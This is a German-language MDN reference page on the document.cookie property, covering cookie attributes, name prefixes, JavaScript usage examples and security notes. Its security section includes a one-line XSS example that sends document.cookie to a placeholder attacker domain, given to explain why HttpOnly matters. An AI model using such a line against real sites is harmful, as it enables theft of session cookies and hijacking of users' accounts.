---
title: "Dokument: cookie-Eigenschaft"
short-title: cookie
slug: Web/API/Document/cookie
l10n:
  sourceCommit: 6f74293df316e3eadc028da68c6027d5ce504768
---

{{APIRef("DOM")}}

Mit der Eigenschaft `cookie` von [`Document`](/de/docs/Web/API/Document) können Sie die mit dem Dokument verknüpften [Cookies](/de/docs/Web/HTTP/Guides/Cookies) lesen und schreiben.
Sie dient als Getter und Setter für die tatsächlichen Werte der Cookies.

> [!NOTE]
> `document.cookie` kann Leistungsprobleme verursachen, da es sich um eine synchrone API handelt. Beim Lesen von Cookies über Prozessgrenzen hinweg oder bei E/A-Operationen blockiert sie den Hauptthread. Entwickler sollten nach Möglichkeit die asynchrone [Cookie Store API](/de/docs/Web/API/Cookie_Store_API) verwenden, um Cookies zu verwalten.

## Wert

Ein String mit einer durch Semikolons getrennten Liste aller Cookies (d.h. `key=value`-Paare).
Beachten Sie, dass jeder _Schlüssel_ und jeder _Wert_ von Whitespace (Leerzeichen und Tabulatorzeichen) umgeben sein kann: {{RFC(6265)}} schreibt zwar ein einzelnes Leerzeichen nach jedem Semikolon vor, manche User-Agents halten sich jedoch möglicherweise nicht daran.

Wenn das Dokument nicht über HTTP oder HTTPS geladen wurde, etwa wenn eine Seite aus einer lokalen Datei mit einer `file:`-URL geöffnet wurde, ist der Wert immer ein leerer String. Eine Zuweisung an die Eigenschaft hat dann keine Wirkung.
Dasselbe gilt für ein Dokument, das nicht in einem Fenster oder Frame angezeigt wird, beispielsweise eines, das mit [`DOMImplementation.createHTMLDocument()`](/de/docs/Web/API/DOMImplementation/createHTMLDocument) erstellt wurde.
Um Seiten, die Cookies verwenden, auf Ihrem eigenen Computer zu testen, stellen Sie sie über einen [lokalen Testserver](/de/docs/Learn_web_development/Howto/Tools_and_setup/set_up_a_local_testing_server) bereit.

Sie können dieser Eigenschaft auch einen String der Form `"key=value"` zuweisen, um das angegebene Cookie zu setzen oder zu aktualisieren. Beachten Sie, dass Sie mit dieser Methode jeweils nur ein einzelnes Cookie setzen oder aktualisieren können. Berücksichtigen Sie außerdem Folgendes:

- Auf das Schlüssel-Wert-Paar können optional die folgenden Cookie-Attributwerte folgen, jeweils eingeleitet durch ein Semikolon:
  - `;domain=domain` (z. B. `example.com` oder `subdomain.example.com`): Der Host, an den das Cookie gesendet wird.
    Wenn kein Wert angegeben wird, wird standardmäßig der Hostteil der Adresse des aktuellen Dokuments verwendet. Das Cookie ist dann auf Subdomains nicht verfügbar.
    Wird eine Domain angegeben, sind Subdomains immer eingeschlossen.
    Anders als in früheren Spezifikationen werden führende Punkte in Domainnamen ignoriert. Browser können sich jedoch weigern, ein Cookie zu setzen, dessen Domainname solche Punkte enthält.

    > [!NOTE]
    > Die Domain _muss_ mit der Domain des JavaScript-Ursprungs übereinstimmen.
    > Der Versuch, Cookies für fremde Domains zu setzen, wird ohne Fehlermeldung ignoriert.

  - `;expires=date-in-UTCString-format`: Das Ablaufdatum des Cookies. Wenn weder `expires` noch `max-age` angegeben ist, läuft es am Ende der Sitzung ab.

    > [!WARNING]
    > Wenn der Schutz der Privatsphäre der Benutzer wichtig ist, sollte jede Webanwendung Cookie-Daten nach einer bestimmten Zeitspanne ungültig machen, statt sich dabei auf den Browser zu verlassen.
    > Viele Browser erlauben Benutzern festzulegen, dass Cookies nie ablaufen, was nicht unbedingt sicher ist.

    Hilfe beim Formatieren dieses Werts finden Sie unter {{jsxref("Date.toUTCString()")}}.

  - `;max-age=max-age-in-seconds`: Die maximale Lebensdauer des Cookies in Sekunden (z. B. `60*60*24*365` oder 31536000 für ein Jahr).

  - `;partitioned`: Gibt an, dass das Cookie in partitioniertem Speicher gespeichert werden soll. Weitere Einzelheiten finden Sie unter [Cookies Having Independent Partitioned State (CHIPS)](/de/docs/Web/Privacy/Guides/Third-party_cookies/Partitioned_cookies).

  - `;path=path`: Der Wert des `Path`-Attributs des Cookies (weitere Informationen finden Sie unter [Festlegen, wohin Cookies gesendet werden](/de/docs/Web/HTTP/Guides/Cookies#define_where_cookies_are_sent)).

  - `;samesite`: Das `SameSite`-Attribut eines {{httpheader("Set-Cookie")}}-Headers kann vom Server gesetzt werden, um festzulegen, wann das Cookie gesendet wird. Mögliche Werte sind `lax`, `strict` und `none` (siehe auch [Drittanbieter-Cookies mit `SameSite` steuern](/de/docs/Web/HTTP/Guides/Cookies#controlling_third-party_cookies_with_samesite)).
    - Beim Wert `lax` wird das Cookie bei allen Same-Site-Anfragen und bei GET-Anfragen im Rahmen einer Top-Level-Navigation gesendet.
      Das reicht für das Tracking von Benutzern aus, verhindert aber viele {{Glossary("CSRF", "Cross-Site-Request-Forgery")}}-Angriffe (CSRF).
      Dies ist der Standardwert in modernen Browsern.
    - Der Wert `strict` verhindert, dass der Browser das Cookie in Cross-Site-Browsing-Kontexten an die Zielseite sendet, selbst wenn einem gewöhnlichen Link gefolgt wird.
    - Der Wert `none` legt ausdrücklich fest, dass keine Einschränkungen gelten.
      Das Cookie wird bei allen Anfragen gesendet – sowohl bei Cross-Site- als auch bei Same-Site-Anfragen.

  - `;secure`: Legt fest, dass das Cookie nur über ein sicheres Protokoll übertragen werden darf.

- Für den String des Cookie-Werts kann {{jsxref("Global_Objects/encodeURIComponent", "encodeURIComponent()")}} verwendet werden, um sicherzustellen, dass er keine Kommata, Semikolons oder Whitespace enthält, die in Cookie-Werten nicht zulässig sind.
- Der Cookie-Name kann ein Präfix haben, das in unterstützenden User-Agents bestimmte Einschränkungen für die Attribute des Cookies vorgibt. Alle Cookie-Präfixe beginnen mit einem doppelten Unterstrich (`__`) und enden mit einem Bindestrich (`-`). Die folgenden Präfixe sind definiert:
  - **`__Secure-`**: Cookies, deren Namen mit `__Secure-` beginnen, müssen von einer sicheren Seite (HTTPS) mit dem Attribut `Secure` gesetzt werden.
  - **`__Host-`**: Cookies, deren Namen mit `__Host-` beginnen, müssen von einer sicheren Seite (HTTPS) mit dem Attribut `Secure` gesetzt werden. Außerdem darf für sie kein `Domain`-Attribut angegeben sein, und das `Path`-Attribut muss auf `/` gesetzt sein. Dadurch wird gewährleistet, dass solche Cookies nur an den Host gesendet werden, der sie gesetzt hat, und nicht an andere Hosts der Domain. Zudem gilt das Cookie damit für den gesamten Host und kann auf keinem Pfad dieses Hosts überschrieben werden. Diese Kombination kommt der Behandlung des Ursprungs als Sicherheitsgrenze so nahe wie möglich.
  - **`__Http-`**: Cookies, deren Namen mit `__Http-` beginnen, müssen von einer sicheren Seite (HTTPS) mit dem Flag `Secure` gesetzt werden. Zusätzlich muss das Attribut `HttpOnly` gesetzt sein, um nachzuweisen, dass sie über den `Set-Cookie`-Header gesetzt wurden. Sie können nicht über JavaScript-Funktionen wie `Document.cookie` oder die [Cookie Store API](/de/docs/Web/API/Cookie_Store_API) gesetzt oder geändert werden.
  - **`__Host-Http-`**: Cookies, deren Namen mit `__Host-Http-` beginnen, müssen von einer sicheren Seite (HTTPS) mit dem Flag `Secure` gesetzt werden. Zudem muss das Attribut `HttpOnly` gesetzt sein, um nachzuweisen, dass sie über den `Set-Cookie`-Header gesetzt wurden. Darüber hinaus gelten für sie dieselben Einschränkungen wie für Cookies mit dem Präfix `__Host-`. Diese Kombination kommt der Behandlung des Ursprungs als Sicherheitsgrenze so nahe wie möglich und stellt zugleich sicher, dass Entwickler und Serverbetreiber wissen, dass der Geltungsbereich des Cookies auf HTTP-Anfragen beschränkt ist.

  > [!NOTE]
  > Der Bindestrich gilt als Teil des Präfixes.

  > [!NOTE]
  > Diese Flags können nur mit dem Attribut `secure` gesetzt werden.

> [!NOTE]
> Die Eigenschaft `document.cookie` ist eine [Accessor-Eigenschaft](/de/docs/Web/JavaScript/Reference/Global_Objects/Object/defineProperty#description) mit nativen _Setter_- und _Getter_-Funktionen und folglich _keine_ [Dateneigenschaft](/de/docs/Web/JavaScript/Reference/Global_Objects/Object/defineProperty#description) mit einem Wert: Was Sie schreiben, ist nicht dasselbe wie das, was Sie lesen. Jeder Zugriff wird stets vom JavaScript-Interpreter vermittelt.

## Beispiele

### Beispiel 1: Einfache Verwendung

```html
<button id="show">Show cookies</button>
<button id="clear">Clear</button>
<div>
  <code id="cookie-value"></code>
</div>
```

```js
const showBtn = document.getElementById("show");
const clearBtn = document.getElementById("clear");
const output = document.getElementById("cookie-value");

// Note that we are setting `SameSite=None;` in this example because the example
// needs to work cross-origin.
// It is more common not to set the `SameSite` attribute, which results in the default,
// and more secure, value of `SameSite=Lax;`
document.cookie = "name=Oeschger; SameSite=None; Secure";
document.cookie = "favorite_food=tripe; SameSite=None; Secure";

showBtn.addEventListener("click", () => {
  output.textContent = `> ${document.cookie}`;
});
clearBtn.addEventListener("click", () => {
  output.textContent = "";
});
```

{{EmbedLiveSample('Example_1_Simple_usage', 200, 72)}}

### Beispiel 2: Ein Beispiel-Cookie namens test2 abrufen

```html
<button id="show">Show cookie value</button>
<button id="clear">Clear</button>
<div>
  <code id="cookie-value"></code>
</div>
```

```js
const showBtn = document.getElementById("show");
const clearBtn = document.getElementById("clear");
const output = document.getElementById("cookie-value");

// Note that we are setting `SameSite=None;` in this example because the example
// needs to work cross-origin.
// It is more common not to set the `SameSite` attribute, which results in the default,
// and more secure, value of `SameSite=Lax;`
document.cookie = "test1=Hello; SameSite=None; Secure";
document.cookie = "test2=World; SameSite=None; Secure";

showBtn.addEventListener("click", () => {
  const cookieValue = document.cookie
    .split("; ")
    .find((row) => row.startsWith("test2="))
    ?.split("=")[1];
  output.textContent = `> ${cookieValue}`;
});
clearBtn.addEventListener("click", () => {
  output.textContent = "";
});
```

{{EmbedLiveSample('Example_2_Get_a_sample_cookie_named_test2', 200, 72)}}

### Beispiel 3: Etwas nur einmal ausführen

Um den folgenden Code zu verwenden, ersetzen Sie bitte jedes Vorkommen von
`doSomethingOnlyOnce` (dem Namen des Cookies) durch einen eigenen Namen.

```html
<button id="do-once">Only do something once</button>
<button id="clear">Clear</button>
<div>
  <code id="output"></code>
</div>
```

```js
const doOnceBtn = document.getElementById("do-once");
const clearBtn = document.getElementById("clear");
const output = document.getElementById("output");

doOnceBtn.addEventListener("click", () => {
  if (
    !document.cookie
      .split("; ")
      .find((row) => row.startsWith("doSomethingOnlyOnce"))
  ) {
    // Note that we are setting `SameSite=None;` in this example because the example
    // needs to work cross-origin.
    // It is more common not to set the `SameSite` attribute, which results in the default,
    // and more secure, value of `SameSite=Lax;`
    document.cookie =
      "doSomethingOnlyOnce=true; expires=Fri, 31 Dec 9999 23:59:59 GMT; SameSite=None; Secure";

    output.textContent = "> Do something here!";
  }
});
clearBtn.addEventListener("click", () => {
  output.textContent = "";
});
```

{{EmbedLiveSample('Example_3_Do_something_only_once', 200, 72)}}

### Beispiel 4: Das vorherige Cookie zurücksetzen

```html
<button id="reset">Reset only once cookie</button>
<button id="clear">Clear</button>
<div>
  <code id="output"></code>
</div>
```

```js
const resetBtn = document.getElementById("reset");
const clearBtn = document.getElementById("clear");
const output = document.getElementById("output");

resetBtn.addEventListener("click", () => {
  // Note that we are setting `SameSite=None;` in this example because the example
  // needs to work cross-origin.
  // It is more common not to set the `SameSite` attribute, which results in the default,
  // and more secure, value of `SameSite=Lax;`
  document.cookie =
    "doSomethingOnlyOnce=; expires=Thu, 01 Jan 1970 00:00:00 GMT; SameSite=None; Secure";

  const output = document.getElementById("reset-once");
  output.textContent = "> Reset!";
});
clearBtn.addEventListener("click", () => {
  output.textContent = "";
});
```

{{EmbedLiveSample('Example_4_Reset_the_previous_cookie', 200, 72)}}

### Beispiel 5: Prüfen, ob ein Cookie vorhanden ist

```html
<button id="check">Check a cookie exists</button>
<button id="clear">Clear</button>
<div>
  <code id="output"></code>
</div>
```

```js
const checkBtn = document.getElementById("check");
const clearBtn = document.getElementById("clear");
const output = document.getElementById("output");

// Note that we are setting `SameSite=None;` in this example because the example
// needs to work cross-origin.
// It is more common not to set the `SameSite` attribute, which results in the default,
// and more secure, value of `SameSite=Lax;`
document.cookie = "reader=1; SameSite=None; Secure";

checkBtn.addEventListener("click", () => {
  if (
    document.cookie.split(";").some((item) => item.trim().startsWith("reader="))
  ) {
    output.textContent = '> The cookie "reader" exists';
  } else {
    output.textContent = '> The cookie "reader" does not exist';
  }
});
clearBtn.addEventListener("click", () => {
  output.textContent = "";
});
```

{{EmbedLiveSample('Example_5_Check_a_cookie_existence', 200, 72)}}

### Beispiel 6: Prüfen, ob ein Cookie einen bestimmten Wert hat

```html
<button id="check">Check that a cookie has a specific value</button>
<button id="clear">Clear</button>
<div>
  <code id="output"></code>
</div>
```

```js
const checkBtn = document.getElementById("check");
const clearBtn = document.getElementById("clear");
const output = document.getElementById("output");

checkBtn.addEventListener("click", () => {
  if (document.cookie.split(";").some((item) => item.includes("reader=1"))) {
    output.textContent = '> The cookie "reader" has a value of "1"';
  }
});
clearBtn.addEventListener("click", () => {
  output.textContent = "";
});
```

{{EmbedLiveSample('Example_6_Check_that_a_cookie_has_a_specific_value', 200, 72)}}

## Sicherheit

Beachten Sie, dass das Attribut `path` _nicht_ davor schützt, dass ein Cookie unbefugt von einem anderen Pfad aus gelesen wird.
Diese Einschränkung lässt sich mithilfe des DOM leicht umgehen, beispielsweise indem ein verborgenes {{HTMLElement("iframe")}}-Element mit dem Pfad des Cookies erstellt und anschließend auf die Eigenschaft `contentDocument.cookie` dieses iframes zugegriffen wird.
Aufgrund der [Same-Origin-Policy](/de/docs/Web/Security/Defenses/Same-origin_policy) lässt sich das Cookie nur durch die Verwendung einer anderen Domain oder Subdomain schützen.

Cookies werden in Webanwendungen häufig verwendet, um einen Benutzer und dessen authentifizierte Sitzung zu identifizieren.
Wenn ein Cookie aus einer Webanwendung gestohlen wird, kann die Sitzung des authentifizierten Benutzers übernommen werden.
Zu den üblichen Methoden zum Diebstahl von Cookies gehören [Social Engineering](<https://en.wikipedia.org/wiki/Social_engineering_(security)>) und das Ausnutzen einer {{Glossary("Cross-site_scripting", "Cross-Site-Scripting")}}-Schwachstelle (XSS) in der Anwendung:

```js
new Image().src = `http://www.evil-domain.com/steal-cookie.php?cookie=${document.cookie}`;
```

Das Cookie-Attribut `HTTPOnly` kann dazu beitragen, diesen Angriff abzuschwächen, indem es den Zugriff auf den Cookie-Wert über JavaScript verhindert.
Weitere Informationen finden Sie unter [Cookies and Security](https://humanwhocodes.com/blog/2009/05/12/cookies-and-security/).

## Hinweise

- Seit Firefox 2 steht mit [WHATWG DOM Storage](/de/docs/Web/API/Web_Storage_API) ein besserer Mechanismus für die clientseitige Speicherung zur Verfügung.
- Sie können ein Cookie löschen, indem Sie seine Ablaufzeit auf null setzen.
- Bedenken Sie: Je mehr Cookies Sie haben, desto mehr Daten werden bei jeder Anfrage zwischen Server und Client übertragen.
  Dadurch wird jede Anfrage langsamer.
  Wenn Sie Daten speichern möchten, die nur auf dem Client benötigt werden, wird die Verwendung von [WHATWG DOM Storage](/de/docs/Web/API/Web_Storage_API) dringend empfohlen.
- [RFC 2965](https://datatracker.ietf.org/doc/html/rfc2965) (Abschnitt 5.3, „Implementation Limits“) legt fest, dass es **keine maximale Länge** für den Schlüssel oder Wert eines Cookies geben sollte, und ermutigt Implementierungen, **beliebig große Cookies** zu unterstützen.
  Die maximale Größe unterscheidet sich zwangsläufig je nach Browserimplementierung. Ziehen Sie daher die Dokumentation des jeweiligen Browsers zurate.

Der Unterschied zwischen dem Lesen und dem Setzen der Accessor-Eigenschaft `document.cookie` liegt in der Client-Server-Natur von Cookies, die sich von anderen Methoden zur Speicherung auf dem Client (wie beispielsweise [localStorage](/de/docs/Web/API/Web_Storage_API)) unterscheidet:

- Der Server weist den Client an, ein Cookie zu speichern:

  ```http
  HTTP/1.0 200 OK
  Content-type: text/html
  Set-Cookie: cookie_name1=cookie_value1
  Set-Cookie: cookie_name2=cookie_value2; expires=Sun, 16 Jul 3567 06:23:41 GMT

  [content of the page here]
  ```

- Der Client sendet seine zuvor gespeicherten Cookies an den Server zurück:

  ```http
  GET /sample_page.html HTTP/1.1
  Host: www.example.org
  Cookie: cookie_name1=cookie_value1; cookie_name2=cookie_value2
  Accept: */*
  ```

## Spezifikationen

{{Specifications}}

## Browser-Kompatibilität

{{Compat}}

## Siehe auch

- [HTTP-Cookies](/de/docs/Web/HTTP/Guides/Cookies)
- [DOM Storage](/de/docs/Web/API/Web_Storage_API)
- [`URL.pathname`](/de/docs/Web/API/URL/pathname)
- {{jsxref("Date.toUTCString()")}}
- [RFC 2965](https://datatracker.ietf.org/doc/html/rfc2965)
